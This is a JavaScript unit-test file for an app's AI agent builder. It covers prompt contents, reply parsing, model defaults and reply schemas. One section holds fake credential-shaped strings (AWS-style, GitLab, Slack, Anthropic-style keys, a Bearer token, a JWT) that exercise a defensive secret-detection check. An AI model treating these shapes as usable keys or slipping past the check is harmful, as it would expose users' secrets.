// Build with agent: agent.js in Node, then the bar on the Settings page's mock host in Chromium.
// node tests/agent-builder.test.js [out dir]   (PLAYWRIGHT = the playwright module, CHROMIUM = its browser)
const path = require("path");
const fs = require("fs");
const A = require(path.join(__dirname, "..", "settings", "agent.js"));
const { growth } = require("./lib/growth");
const { withPresets } = require("./lib/presets");
const { withOldRings } = require("./lib/stock-rings");
const out = process.argv[2] || path.join(__dirname, "out");
let n = 0;
const ok = (c, m) => { if (!c) { console.error("FAIL: " + m); process.exit(1); } n++; };

// A catalog like builder.js agentCatalog() builds, plus a step type agent.js has no spec for
const CAT = {
  steps: [
    { type: "ai", title: "Ask an AI", desc: "Transform text.", example: { type: "ai", panel: true, model: "haiku", web: true, instruction: "", message: "{selection}" } },
    { type: "if", title: "If text…", desc: "Tests text.", example: { type: "if", source: "selection", test: "contains", values: [], pattern: "", n: 280 } },
    { type: "paste", title: "Paste text", desc: "Pastes.", example: { type: "paste", text: "{result}" } },
    { type: "notify", title: "Show a message", desc: "Shows a message.", example: { type: "notify", text: "Done" } },
    { type: "open", title: "Open a website", desc: "Opens a URL.", example: { type: "open", url: "https://" } },
    { type: "media", title: "Control the music", desc: "Spotify.", example: { type: "media", action: "playpause" } },
    { type: "beep", title: "Beep", desc: "A new step.", example: { type: "beep", times: 2, loud: true, sound: "ding", words: [] } },
  ],
  enums: { media: ["playpause", "next", "previous"], ifTest: ["contains", "link", "longer", "is", "above"] },
  vars: ["selection", "prompt", "clipboard", "result", "link", "date", "decision"].map((name) => ({ name, label: name })),
  recipes: [
    { title: "Improve writing", pill: { label: "Improve", steps: [{ type: "ai", model: "haiku", instruction: "Rewrite it.", message: "{selection}" }, { type: "paste", text: "{result}" }] } },
    { title: "Translate to…", pill: { label: "To English", steps: [{ type: "ai", model: "haiku", instruction: "Translate.", message: "{selection}" }, { type: "paste", text: "{result}" }] } },
    { title: "Run a program", pill: { label: "Program", steps: [{ type: "run", command: "", args: "" }] } },
  ],
  rules: [{ value: "nothing" }, { value: "text" }, { value: "contains" }],
  slots: ["top", "left", "right", "bottom"],
  kind: "selection",
  models: [
    { id: "haiku", name: "Haiku", provider: "anthropic", model: "claude-haiku-5-5" },
    { id: "sonnet", name: "Sonnet", provider: "anthropic", model: "claude-sonnet-5-5" },
    { id: "flash", name: "Gemini Flash", provider: "google", model: "gemini-3-flash" },
  ],
  defaultModel: "haiku",
  rings: [{ id: "text", name: "Text", when: ["any text is selected"], pills: ["Spelling", "Improve"], current: true }],
  pill: null,
};
const withPill = Object.assign({}, CAT, { pill: { id: "p1", label: "Improve", input: "none", hint: "", steps: CAT.recipes[0].pill.steps } });

// System prompt
const sys = A.systemPrompt(CAT);
ok(!sys.includes("\n- answer: "), "no Show an answer step: Ask AI's panel does it");
for (const t of ["ai", "if", "paste", "open", "media", "beep"]) ok(sys.includes(`\n- ${t}: `), "every step type is listed: " + t);
ok(sys.includes("Rondell"), "names the app Rondell");
ok(/- haiku: Haiku, anthropic claude-haiku-5-5/.test(sys) && sys.includes("- flash: Gemini Flash, google gemini-3-flash"), "models with ids and providers");
ok(sys.includes("Default model: haiku"), "default model");
ok(sys.includes("action: playpause|next|previous") && sys.includes("test: contains|link|longer|is|above"), "allowed values from the catalog");
ok(sys.includes("times: number") && sys.includes("loud: true/false") && sys.includes("words: array"), "a step without a spec is described from its example");
ok(sys.includes("{selection}: the selected text") && sys.includes("{prompt}:"), "template variables");
ok(sys.includes("Text (text): opens when any text is selected; pills: Spelling, Improve <- current ring"), "rings for context");
ok(sys.includes('Improve writing: {"label":"Improve"') && !sys.includes("Translate to…:"), "recipes as examples, one per step combination");
ok(!sys.includes("Run a program:"), "placeholder recipes are left out");
ok(sys.includes('{"action":"ask","question":"…"}') && sys.includes("API keys"), "ask form and strict rules");
ok(!sys.includes("Open pill") && A.systemPrompt(withPill).includes('Open pill (JSON):\n{"label":"Improve","steps":[{"type":"ai"'), "the open pill only when editing");
ok(!A.systemPrompt(withPill).includes('"id":"p1"'), "no pill ids in the prompt");
ok(sys.length < 9100, "compact (Show it when's sources (Site too) and tests take a line, Where and Under one, Ask AI's questions with Find by text and the If's a few, what a model makes one more): " + sys.length);

// Conversation
ok(A.message([{ role: "user", text: "Translate to German" }]) === "Translate to German", "one turn is the request");
const m2 = A.message([{ role: "user", text: "Translate" }, { role: "assistant", text: "{}" }, { role: "user", text: "use Gemini" }]);
ok(m2.startsWith("Earlier in this conversation:\nUser: Translate\nYou: {}") && m2.endsWith("Now the user says: use Gemini"), "follow-ups carry the earlier turns");

// Replies
let r = A.parseReply('```json\n{"action":"create","pill":{"label":"German","steps":[{"type":"ai","model":"sonnet","instruction":"Translate into German.","message":"{selection}"},{"type":"paste"}]}}\n```', { ...CAT, asked: "Translate it to German with Sonnet" });
ok(r.ok && r.action === "create" && r.pill.steps.length === 2 && r.pill.steps[0].model === "sonnet", "code fences are fine");

ok(r.pill.steps[1].text === "{result}" && r.pill.input === "none" && !r.warnings.length, "defaults fill missing fields");
// The builder never picks a model: one the user didn't name becomes the default (its note about it goes); named by its
// id, name, provider model or a word of them it stays; an edit keeps the open pill's own; Jev stays
const picked = (cat, note = "I assumed you wanted Sonnet.") => A.parseReply(JSON.stringify({ action: cat.pill ? "edit" : "create", note, pill: { label: "Note it", steps: [
  { type: "ai", model: "sonnet", instruction: "Transcribe it.", message: "{selection}" }, { type: "if", test: "link", yesSteps: [{ type: "ai", panel: true, model: "flash", message: "{selection}" }] }] } }), cat);
r = picked({ ...CAT, asked: "when a YouTube link is selected, transcribe it and paste it into a new note" });
ok(r.ok && r.pill.steps[0].model === "haiku" && r.pill.steps[1].yesSteps[0].model === "haiku" && r.note === "", "a model nobody named is the default, in lanes too, and its note goes: " + JSON.stringify(r.pill.steps) + " " + r.note);
ok(picked({ ...CAT, asked: "transcribe it" }, "Paste it where you like.").note === "Paste it where you like.", "a note about something else stays");
ok(picked({ ...CAT, asked: "transcribe it" }, "Uses Sonnet. Set the folder in step 2.").note === "Set the folder in step 2.", "only the sentence naming the swapped model goes");
// no models yet: the default is the fast preset the first key makes, kept without a warning (one would ask for a repair)
r = A.parseReply(JSON.stringify({ action: "create", pill: { label: "S", steps: [{ type: "ai", model: "fast", message: "{selection}" }, { type: "ai", model: "gpt", message: "{selection}" }] } }), { ...CAT, models: [], defaultModel: "fast", asked: "summarize" });
ok(r.ok && r.pill.steps.every((x) => x.model === "fast") && r.warnings.join().split("Unknown model").length === 2, "with no models the default fast is kept, only an unknown one warns: " + r.warnings.join(" | "));
const gem = { ...CAT, defaultModel: "flash", models: [CAT.models[2], { id: "pro", name: "Gemini Pro", provider: "google", model: "gemini-3-pro" }] };
const gemPick = (asked) => A.parseReply(JSON.stringify({ action: "create", pill: { label: "S", steps: [{ type: "ai", panel: true, model: "pro", message: "{selection}" }] } }), { ...gem, asked }).pill.steps[0].model;
ok(gemPick("summarize it, use pro") === "pro" && gemPick("summarize it with the pro one") === "pro", "a common word names the one model that has it after use or with");
ok(gemPick("translate with gemini") === "flash" && gemPick("make a pro summary") === "flash", "a word the default shares, or a common one said in passing, keeps the default");
for (const said of ["use sonnet for it", "with claude-sonnet-5-5", "Sonnet please", "the gemini one for the answer"]) {
  const m = picked({ ...CAT, asked: "transcribe it\n" + said }).pill.steps;
  ok(said.includes("gemini") ? m[0].model === "haiku" && m[1].yesSteps[0].model === "flash" : m[0].model === "sonnet", `named (${said}): kept: ` + JSON.stringify(m));
}
ok(picked({ ...CAT, asked: "open the chat panel in a flash" }).pill.steps[1].yesSteps[0].model === "haiku", "common words in a model's name don't name it");
const hadSonnet = { ...CAT, asked: "make it shorter", pill: { id: "p9", label: "Note it", input: "none", hint: "", steps: [{ type: "ai", model: "sonnet", instruction: "Transcribe.", message: "{selection}" }] } };
ok(picked(hadSonnet).pill.steps[0].model === "sonnet", "an edit keeps a model the open pill already used");
ok(A.parseReply(JSON.stringify({ action: "create", pill: { label: "J", steps: [{ type: "ai", id: "s1", model: "jev", questions: [{ kind: "yesno", text: "Q?" }] }] } }), { ...CAT, asked: "is it a scam" }).pill.steps[0].model === "jev", "Jev stays");
ok(/model: leave it out \(the default\)/.test(sys) && /Never pick one or mention models in note/.test(sys) && !/"model":"haiku"/.test(sys), "the prompt: leave model out, never pick one; no example names a model");
ok(A.systemPrompt({ ...CAT, rings: [{ id: "q", name: "Quick", when: [], keys: ["Alt + Q"], gesture: true, pills: ["Notes"], current: true }] }).includes("- Quick (q): opens when keys Alt + Q or its mouse gesture; pills: Notes <- current ring"),
  "the current ring's keys and gesture are its triggers");
r = A.parseReply('Here you go: {"action":"ask","question":"Which language?"} Hope that helps', CAT);
ok(r.ok && r.action === "ask" && r.question === "Which language?", "a question back");
r = A.parseReply("Sure, I made a pill for that.", CAT);
ok(!r.ok && /no JSON/.test(r.error), "prose is an error");
ok(!A.parseReply("", CAT).ok, "empty is an error");
r = A.parseReply(JSON.stringify({ action: "create", pill: { label: "X", steps: [{ type: "teleport" }, { type: "media", action: "next", volume: 3 }] } }), CAT);
ok(r.ok && r.pill.steps.length === 1 && r.pill.steps[0].action === "next" && !("volume" in r.pill.steps[0]), "unknown steps and fields are dropped");
ok(r.warnings.some((w) => /teleport/.test(w)) && r.warnings.some((w) => /volume/.test(w)), "and reported");
r = A.parseReply(JSON.stringify({ action: "create", pill: { label: "Y", steps: [{ type: "ai", model: "gpt-9", instruction: "Hi" }, { type: "ai", panel: true, model: "Gemini Flash", message: "{prompt}", web: "true" }] } }), { ...CAT, asked: "answer with Gemini Flash" });
ok(r.pill.steps[0].model === "haiku" && r.warnings.some((w) => /gpt-9/.test(w)), "an unknown model falls back to the default");
ok(r.pill.steps[1].model === "flash" && r.pill.steps[1].web === true && r.pill.steps[1].panel === true, "a model by name; booleans");
ok(r.pill.input === "prompt" && r.warnings.some((w) => /type first/.test(w)), "{prompt} turns on typing first");
r = A.parseReply(JSON.stringify({ action: "create", pill: { label: "Z", steps: [{ type: "if", test: "link", n: "many", yes: "maybe" }, { type: "media", action: "NEXT" }] } }), CAT);
ok(r.pill.steps[0].n === 280 && !("yes" in r.pill.steps[0]) && r.warnings.includes("Ignored yes on If text…") && A.needsRepair(r), "invalid values keep the step's defaults; an old outcome is ignored and repaired (a lane ends the pill with a stop step)");
ok(r.pill.steps[1].action === "next", "enum values are matched loosely");
r = A.parseReply(JSON.stringify({ action: "create", pill: { label: "Beeper", steps: [{ type: "beep", times: "3", words: "a, b" }] } }), CAT);
ok(r.ok && r.pill.steps[0].times === 3 && r.pill.steps[0].loud === true && r.pill.steps[0].words.join() === "a,b", "derived fields are checked too");
r = A.parseReply(JSON.stringify({ action: "create", pill: { label: "K", steps: [{ type: "open", url: "https://x.test/?key=sk-ant-api03-abcdefghijklmnopqrstuvwx" }] } }), CAT);
ok(!r.ok && /API key/.test(r.error), "API keys are refused");
// anything keyShapes calls a key, as the builder's check on what the user types (N60)
for (const k of ["AKIAIOSFODNN7EXAMPLE", "glpat-" + "abcdEFGH12345678", "aB3dE6gH9jK2mN5pQ8sT1vW4", "Bearer " + "abcdefghijklmnopqrstuv"]) {
  r = A.parseReply(JSON.stringify({ action: "create", pill: { label: "K", steps: [{ type: "api", url: "https://x.test/", headers: "Authorization: " + k }, { type: "paste" }] } }), CAT);
  ok(!r.ok && r.error === "The reply contains what looks like an API key, so it wasn't used.", "a reply holding " + k + " is refused: " + JSON.stringify(r.error));
}
r = A.parseReply(JSON.stringify({ action: "create", pill: { label: "Gh", steps: [{ type: "api", url: "https://api.github.com/user", headers: "Authorization: Bearer {key.github}" }, { type: "open", url: "https://example.com/search?q={selection}" }] } }), CAT);
ok(r.ok, "a reply with a {key.name} and plain links still parses: " + r.error);
// a long mixed id inside a link is an id there (a playlist, a list, a document); a sure key shape is refused anywhere
const LINKS = ["https://open.spotify.com/playlist/37i9dQZF1DXcBWIGoYBM5M", "https://www.youtube.com/watch?v=dQw4w9WgXcQ&list=PLFgquLnL59alCl_2TQvOiD5Vgm1hCaGSI", "https://docs.google.com/document/d/1BxiMVs0XRA5nFMdKvBdBZjgmUUqptlbs74OgvE2upms/edit"];
for (const url of LINKS) {
  r = A.parseReply(JSON.stringify({ action: "create", pill: { label: "L", steps: [{ type: "open", url }] } }), CAT);
  ok(r.ok, "a reply with " + url + " parses: " + r.error);
}
for (const url of ["https://x.test/?q=a&key=sk-" + "abcdefghijklmnop1234", "https://x.test/?k=AKIAIOSFODNN7EXAMPLE", "https://x.test/?t=xoxb-" + "1234567890abcdefgh", "https://x.test/?jwt=eyJhbGciOiJIUzI1.eyJzdWIiOiIxMjM0.SflKxwRJSMeKKF2QT4f"]) {
  r = A.parseReply(JSON.stringify({ action: "create", pill: { label: "L", steps: [{ type: "open", url }] } }), CAT);
  ok(!r.ok && /API key/.test(r.error), "a sure key shape in a link is still refused: " + url);
}
r = A.parseReply(JSON.stringify({ action: "create", pill: { label: "L", steps: [{ type: "notify", text: "id 37i9dQZF1DXcBWIGoYBM5M" }] } }), CAT);
ok(!r.ok, "the same mixed run outside a link is refused");
const masked = A.repairMessage("x", '{"url":"' + LINKS[0] + '","note":"aB3dE6gH9jK2mN5pQ8sT1vW4"}', A.parseReply("x", CAT));
ok(masked.includes(LINKS[0]) && masked.includes('"note":"[key removed]"'), "the repair request keeps a link's id and masks a mixed run outside it, the link ending at its quote: " + masked.slice(0, 160));
r = A.parseReply(JSON.stringify({ action: "create", pill: { label: "Nothing", steps: [{ type: "fly" }] } }), CAT);
ok(!r.ok && /fly/.test(r.error), "no usable steps is an error");
r = A.parseReply(JSON.stringify({ action: "edit", pill: { label: "A very long label that goes on and on", steps: [{ type: "paste" }] } }), CAT);
ok(r.ok && r.action === "create" && r.pill.label.length <= 28, "edit with no open pill creates; long labels are cut");
r = A.parseReply(JSON.stringify({ action: "edit", pill: { label: "Improve", steps: [{ type: "ai", model: "flash" }] }, note: "Uses Gemini." }), { ...withPill, asked: "use gemini" });
ok(r.ok && r.action === "edit" && r.note === "Uses Gemini." && r.pill.steps[0].message === "{selection}", "edit keeps its action and note");
ok(!A.parseReply('{"action":"delete"}', CAT).ok, "unknown action");
ok(A.normStep({ type: "if", test: "link" }, CAT).source === "selection", "normStep on its own");
const warned = [];
A.normStep({ type: "ai", panel: true, message: "{prompt}", jev: "on" }, CAT, (w) => warned.push(w));
ok(warned.some((w) => /jev/.test(w)), "an answer step's old jev is ignored: " + warned.join(" | "));
// Show in the chat panel: only when the reply asks for it (a new step's in Settings has it on); off, its web and follow-ups go
// with it, and a step with questions has none
{
  const one = (s) => A.normStep(Object.assign({ type: "ai" }, s), CAT);
  const off = one({ instruction: "Shorter.", web: true, continue: true }), on = one({ panel: true, message: "{prompt}" }), dec = one({ model: "jev", panel: true, web: true, questions: JSON.stringify([{ id: "q1", kind: "yesno", text: "Q?" }]) });
  ok(!("panel" in off) && !("web" in off) && !("continue" in off), "a writing ai without panel: no panel, web or continue: " + JSON.stringify(off));
  ok(on.panel === true && on.web === true && !("continue" in on), "with panel: web on unless said: " + JSON.stringify(on));
  ok(one({ panel: true, web: false, continue: true }).web === false && one({ panel: true, continue: true }).continue === true, "its web and continue as said");
  ok(!("panel" in dec) && !("web" in dec), "a deciding ai has no panel: " + JSON.stringify(dec));
  ok(A.systemPrompt(CAT).split("\n").some((l) => l.startsWith("- ai: ") && l.includes("panel: true/false")) && A.SPECS.ai.fields.continue.top && !A.SPECS.ai.fields.panel.top, "the prompt: panel on ai (lanes too), continue top-only");
}
ok(!/- jev: |- find: |\(or jev\)/.test(A.systemPrompt(CAT)) && !("jev" in A.SPECS) && !("find" in A.SPECS), "no Ask Jev or Find on screen step: Ask AI's questions do it");

// An If with several conditions: conds (JSON text under a schema, as Ask AI's questions), match all (the default) or any;
// one condition is the plain If; ten at most; each condition's source is checked as an If's
const cond = (x) => A.parseReply(JSON.stringify({ action: "create", pill: { label: "C", steps: [{ type: "ai", id: "s1", model: "jev", questions: [{ id: "q1", kind: "yesno", text: "Q?" }, { id: "q2", kind: "yesno", text: "R?" }] }, Object.assign({ type: "if" }, x)] } }), CAT);
r = cond({ conds: JSON.stringify([{ source: "s1.q1", test: "is", values: ["Yes"] }, { source: "s1.q2", test: "is", values: "No", extra: 1 }]) });
let ifs = r.pill.steps[1];
ok(r.ok && ifs.match === "all" && JSON.stringify(ifs.conds) === JSON.stringify([{ source: "s1.q1", test: "is", values: ["Yes"] }, { source: "s1.q2", test: "is", values: ["No"] }])
  && !["source", "test", "values", "n", "pattern"].some((k) => k in ifs) && r.warnings.join() === "Ignored extra in a condition of If text…", "several conditions: all by default, the plain fields gone: " + JSON.stringify(ifs) + " " + r.warnings.join(" | "));
r = cond({ match: "ANY", conds: [{ source: "s1.q1", test: "is", values: ["No"] }, { source: "s9.q1", test: "is", values: ["Yes"] }, { source: "selection" }] });
ok(r.pill.steps[1].match === "any" && r.warnings.some((w) => /\{s9\.q1\} in If text…: s9 isn't a step before it/.test(w)) && r.warnings.some((w) => /A condition of If text… has no test/.test(w))
  && !r.warnings.some((w) => /has no test$/.test(w) && !/condition/.test(w)), "any; a condition's source is checked, one without a test is a repair, the If itself needs none: " + r.warnings.join(" | "));
ifs = cond({ match: "any", conds: [{ source: "s1.q2", test: "is", values: ["No"] }] }).pill.steps[1];
ok(ifs.source === "s1.q2" && ifs.test === "is" && ifs.values[0] === "No" && !("conds" in ifs) && !("match" in ifs), "one condition: the plain If: " + JSON.stringify(ifs));
r = cond({ conds: Array.from({ length: 11 }, () => ({ source: "selection", test: "link" })) });
ok(r.pill.steps[1].conds.length === 10 && r.warnings.some((w) => /10 conditions at most/.test(w)), "ten at most");
ok(!("match" in cond({ match: "any", test: "link" }).pill.steps[1]), "match without conds goes");

// Looks at several texts: "{prompt} + {selection}" (one schema string) is the list; the open pill shows its list so, and
// its quick (an edit that leaves it out keeps it while the step still asks Jev)
r = A.parseReply(JSON.stringify({ action: "create", pill: { label: "L", steps: [{ type: "ai", id: "s1", input: "{prompt} + {selection}", questions: [{ id: "q1", kind: "yesno", text: "Q?" }] }] } }), CAT);
ok(JSON.stringify(r.pill.steps[0].input) === JSON.stringify(["{prompt}", "{selection}"]) && r.pill.input === "prompt" && !r.warnings.filter((w) => !/type first/.test(w)).length, "texts together: a list, and the pill asks for what you type: " + r.warnings.join(" | "));
ok(A.parseReply(JSON.stringify({ action: "create", pill: { label: "L", steps: [{ type: "ai", input: "a + {selection}", questions: [{ kind: "yesno", text: "Q?" }] }] } }), CAT).pill.steps[0].input === "a + {selection}", "a template with a plus in it stays one");
const quickPill = { label: "Q", input: "prompt", steps: [{ type: "ai", id: "s1", model: "jev", input: ["{prompt}", "{selection}"], quick: true, questions: [{ id: "q1", kind: "yesno", name: "Q", text: "Q?" }] }] };
const qc = Object.assign({}, CAT, { pill: quickPill }), qv = A.systemParts(qc)[1];
ok(qv.includes('"input":"{prompt} + {selection}"') && qv.includes('"quick":true'), "the open pill: its texts as one, its quick");
const echo = JSON.parse(/^Open pill \(JSON\):\n(.+)$/m.exec(qv)[1]);
r = A.parseReply(JSON.stringify({ action: "edit", pill: echo }), qc);
ok(r.ok && !r.warnings.length && r.pill.steps[0].quick === true && JSON.stringify(r.pill.steps[0].input) === JSON.stringify(["{prompt}", "{selection}"]) && A.diffPill(quickPill, r.pill, qc).changes === 0, "an edit's echo keeps quick and both texts: " + JSON.stringify(r.pill.steps[0]));
delete echo.steps[0].quick;
ok(A.parseReply(JSON.stringify({ action: "edit", pill: echo }), qc).pill.steps[0].quick === true, "an edit that leaves it out keeps it");
echo.steps[0].model = "haiku"; delete echo.steps[0].questions;
ok(!("quick" in A.parseReply(JSON.stringify({ action: "edit", pill: echo }), qc).pill.steps[0]), "not once it writes");

// The builder makes a quick Ask AI (Answer it's): quick is a field of the pill's own Ask AI steps, the prompt says when to
// use it in one line, and an example keeps it
r = A.parseReply(JSON.stringify({ action: "create", pill: { label: "Ask", input: "prompt", hint: "", steps: [
  { type: "ai", id: "s1", model: "jev", input: "{prompt} + {selection}", quick: true, questions: JSON.stringify([{ id: "q1", kind: "yesno", text: "Is `typed_text` a yes or no question?" }, { id: "q2", kind: "yesno", text: "Is the answer yes?" }]) },
  { type: "if", conds: JSON.stringify([{ source: "s1.q1", test: "is", values: ["Yes"] }, { source: "s1.q2_confidence", test: "above", n: 90 }]) },
  { type: "ai", panel: true, model: "haiku", message: "{prompt}" }] } }), CAT);
ok(r.ok && !r.warnings.length && r.pill.steps[0].quick === true && r.pill.steps[1].conds.length === 2, "a quick Ask AI before the AI's answer: " + JSON.stringify(r.pill.steps[0]) + " " + r.warnings.join(" | "));
ok(!("quick" in A.parseReply(JSON.stringify({ action: "create", pill: { label: "W", steps: [{ type: "ai", instruction: "x", quick: true }] } }), CAT).pill.steps[0]), "a writing ai step has no quick");
ok(A.SPECS.ai.fields.quick.kind === "bool" && A.SPECS.ai.fields.quick.top && sys.includes("quick: true/false")
  && sys.split("\n").filter((l) => l.includes("Answer yes/no questions quickly before asking the AI") && l.includes('"quick":true')).length === 1, "the prompt: quick, and one line on when");
const qRecipe = { title: "Quick yes/no", pill: { label: "Ask", input: "prompt", hint: "", steps: [quickPill.steps[0], { type: "ai", panel: true, model: "haiku", message: "{prompt}" }] } };
ok(A.systemPrompt(Object.assign({}, CAT, { recipes: [qRecipe] })).includes('Quick yes/no: {"label":"Ask","steps":[{"type":"ai","model":"jev","questions":[{"id":"q1","kind":"yesno","name":"Q","text":"Q?"}],"input":"{prompt} + {selection}","quick":true}'), "an example keeps quick");

// An If whose conds are JSON text (the schema's) in a reply that the page's catalog migrates (an old jev step): the
// conditions are a list before the migration, which keeps only a list (state.js normConds)
const listOnly = Object.assign({}, CAT, { migrate: (steps) => steps.map((s) => (s.type === "jev" ? { type: "ai", id: "s1", model: "jev", input: "{selection}", questions: [{ id: "", kind: "yesno", name: "Scam", text: s.question }] }
  : s.type === "if" && !Array.isArray(s.conds) ? Object.assign({}, s, { conds: undefined, source: "selection", test: "contains", values: [] }) : s)) });
const condsText = JSON.stringify([{ source: "s1.decision", test: "is", values: ["Yes"] }, { source: "s1.confidence", test: "above", n: 80 }]);
r = A.parseReply(JSON.stringify({ action: "create", pill: { label: "J", steps: [{ type: "jev", id: "s1", question: "Scam?" }, { type: "if", conds: condsText }] } }), listOnly);
ok(r.ok && !r.warnings.length && r.pill.steps[1].match === "all" && JSON.stringify(r.pill.steps[1].conds.map((c) => c.source)) === '["s1.decision","s1.confidence"]', "conds as JSON text survive the migration: " + JSON.stringify(r.pill.steps[1]) + " " + r.warnings.join(" | "));
r = A.parseReply(JSON.stringify({ action: "create", pill: { label: "J", steps: [{ type: "jev", id: "s1", question: "Scam?" }, { type: "if", conds: "[{" }] } }), listOnly);
ok(r.warnings.includes("conds of If text… isn't JSON"), "and text that isn't JSON says so: " + r.warnings.join(" | "));

// A reply with an old Ask Jev or Find on screen step: the page's catalog migrates it (cat.migrate), never drops it
const seen = [];
const mig = Object.assign({}, CAT, { migrate: (steps) => { seen.push(steps.map((s) => s.type).join()); return steps.map((s) => (s.type === "jev" ? { type: "ai", id: "s1", model: "jev", input: "{selection}", questions: [{ id: "", kind: "yesno", name: "Scam", text: s.question }], sure: 80 } : s)); } });
r = A.parseReply(JSON.stringify({ action: "create", pill: { label: "J", steps: [{ type: "jev", question: "Scam?" }, { type: "paste" }] } }), mig);
ok(r.ok && !r.warnings.length && seen.join() === "jev,paste" && r.pill.steps[0].type === "ai" && r.pill.steps[0].questions[0].text === "Scam?", "an old jev step is migrated: " + JSON.stringify(r.pill.steps[0]));
A.parseReply(JSON.stringify({ action: "create", pill: { label: "P", steps: [{ type: "paste" }] } }), mig);
ok(seen.length === 1, "a reply without one isn't touched");

// The mock host's replies are valid replies
const mock = (text, cat = CAT) => A.parseReply(A.mockReply({ message: text, system: A.systemPrompt(cat), modelId: "haiku" }, CAT.models), { ...cat, asked: text });
r = mock("translate the selection to German with Google Translate");
ok(r.ok && r.pill.steps[0].type === "open" && r.pill.steps[0].url.includes("tl=de"), "mock: Google Translate");
r = mock("ask Jev if it's a scam and show the answer");
ok(r.ok && !r.warnings.length && r.pill.steps[0].type === "ai" && r.pill.steps[0].model === "jev" && r.pill.steps[0].questions.length === 1, "mock: Jev, an Ask AI question: " + r.warnings.join(" | "));
r = mock("make it use Gemini instead", withPill);
ok(r.ok && r.action === "edit" && r.pill.steps[0].model === "flash", "mock: edit");
ok(!mock("nonsense").ok, "mock: an invalid reply");
// A run step already brings a running program to the front: no If or Window steps around it
r = mock("Run a program but if the program is already running it should bring it to the front", { ...CAT, steps: [...CAT.steps, { type: "run", title: "Run a program", desc: "Starts it.", example: { type: "run", command: "", args: "" } }] });
ok(r.ok && !r.warnings.length && r.pill.steps.length === 1 && r.pill.steps[0].type === "run" && !r.pill.steps[0].command, "mock: one plain run step: " + JSON.stringify(r.pill && r.pill.steps));
ok(A.SPECS.run.doc.includes("A run step already brings a running program to the front") && A.systemPrompt({ ...CAT, steps: [...CAT.steps, { type: "run", title: "Run a program", desc: "Starts it.", example: { type: "run" } }] }).includes("is one plain run step, with no if or window steps"), "the prompt says so");
// A new window each time is the one thing a builder's run step may say; a false stays out
const runCat = { ...CAT, steps: [...CAT.steps, { type: "run", title: "Run a program", desc: "Starts it.", example: { type: "run", command: "", args: "" } }] };
r = mock("Run a program in a new window each time", runCat);
ok(r.ok && !r.warnings.length && r.pill.steps.length === 1 && r.pill.steps[0].newCopy === true && !r.pill.steps[0].command, "mock: a new window each time sets newCopy: " + JSON.stringify(r.pill && r.pill.steps));
r = A.parseReply(JSON.stringify({ action: "create", pill: { label: "P", steps: [{ type: "run", newCopy: false }] } }), runCat);
ok(r.ok && !r.warnings.length && !("newCopy" in r.pill.steps[0]), "newCopy false is no field");
ok(A.needsFill({ type: "run", newCopy: true }), "it picks no program: the step still needs one");
ok(A.buildSchema(runCat, "google", 1).properties.pill.properties.steps.items.anyOf.some((v) => v.properties.newCopy && v.properties.newCopy.type === "boolean" && !v.required.includes("newCopy")), "the schema has it, optional");

// Stable and volatile parts of the system prompt: the stable part is the cached prefix
const [stable, volatile] = A.systemParts(withPill);
ok(A.systemPrompt(withPill) === stable + "\n\n" + volatile, "the prompt is the two parts");
ok(!/Default model|Open pill|current ring|Rings \(/.test(stable) && stable.includes("Steps (type:") && stable.includes("Examples:"), "the stable part has no per-request content");
ok(volatile.startsWith("This request:") && volatile.includes("Default model: haiku") && volatile.includes("<- current ring") && volatile.includes("Open pill (JSON):"), "the volatile part does");
const moved = Object.assign({}, CAT, { defaultModel: "sonnet", rings: [{ id: "x", name: "X", when: [], pills: [], current: true }] });
ok(A.systemParts(moved)[0] === A.systemParts(CAT)[0] && A.systemParts(withPill)[0] === A.systemParts(CAT)[0], "and stays the same across rings, pills and the default model");
ok(A.systemParts(CAT)[1].includes('No open pill: use "create"'), "create mode says so");

// The user's model and ring ids are in the stable part and in the schema
const RING = { type: "ring", title: "Open a ring", desc: "Opens one.", example: { type: "ring", ring: "" } };
const ringCat = { ...CAT, steps: CAT.steps.concat(RING), enums: { ...CAT.enums, ringIds: ["r-files", "r-web"] } };
ok(A.systemParts(ringCat)[0].includes("ring: r-files|r-web") && /"haiku"/.test(A.schemaFor(ringCat, "google").schema) && /"r-files"/.test(A.schemaFor(ringCat, "google").schema), "the ring ids in the prompt; the model and ring ids in the schema");
ok(A.systemParts({ ...CAT, models: [], defaultModel: "" })[0].includes("Models (id: name, provider model):\n- none: "), "no models: the prompt says so");
const again = A.parseReply(A.mockReply({ message: A.repairMessage("make it shorter", "{}", { ok: false, error: "x" }), system: A.systemParts(withPill) }, CAT.models), withPill);
ok(again.ok && again.action === "edit", "the mock host reads a repair's request and the open pill: " + JSON.stringify(again));

// Reply schemas, from the same catalog. CAT2 adds a step type with lanes of its own (its agent spec): two with lanes
const BRANCH = { type: "branch", title: "Branch", desc: "Two ways.", example: { type: "branch", question: "" },
  agent: { fields: { question: { kind: "text" }, sure: { kind: "enum", values: [0.6, 0.8], optional: true }, yesSteps: { kind: "steps" }, noSteps: { kind: "steps" } } } };
const CAT2 = Object.assign({}, CAT, { steps: CAT.steps.concat([BRANCH]) });
const walk = (s, f, at = "") => { if (s && typeof s === "object") { f(s, at); for (const k of Object.keys(s)) walk(s[k], f, at + "/" + k); } };
const nodes = (s, test) => { const o = []; walk(s, (x, at) => { if (test(x)) o.push(at); }); return o; };
const variantOf = (s, d, type) => s.$defs["step" + d].anyOf.find((v) => (v.properties.type.const || v.properties.type.enum[0]) === type);
let sc = A.buildSchema(CAT2, "anthropic", 3);
ok(sc.type === "object" && sc.additionalProperties === false && sc.required.join() === "action" && sc.properties.action.enum.join() === "create,edit,ask", "Claude: the reply object");
ok(Object.keys(sc.$defs).sort().join() === "step1,step2,step3" && sc.properties.pill.properties.steps.items.$ref === "#/$defs/step1", "steps by level, no recursion");
ok(variantOf(sc, 1, "ai").properties.type.const === "ai" && variantOf(sc, 1, "ai").properties.model.enum.join() === "haiku,sonnet,flash,jev" && !variantOf(sc, 1, "answer"), "a variant per step type, model ids as an enum (an ai step's also Jev, for its questions)");
ok(variantOf(sc, 1, "if").properties.test.enum.join() === "contains,link,longer,is,above" && variantOf(sc, 1, "media").properties.action.enum.join() === "playpause,next,previous", "enums from the catalog");
ok(variantOf(sc, 1, "if").properties.match.enum.join() === "all,any," && !("type" in variantOf(sc, 1, "if").properties.match), "an optional enum takes null as a value, not a union");
ok(variantOf(sc, 1, "if").properties.conds.type === "string" && !("conds" in variantOf(sc, 2, "if").properties) && !("match" in variantOf(sc, 2, "if").properties), "conds as JSON text and match, in the pill's own steps only");
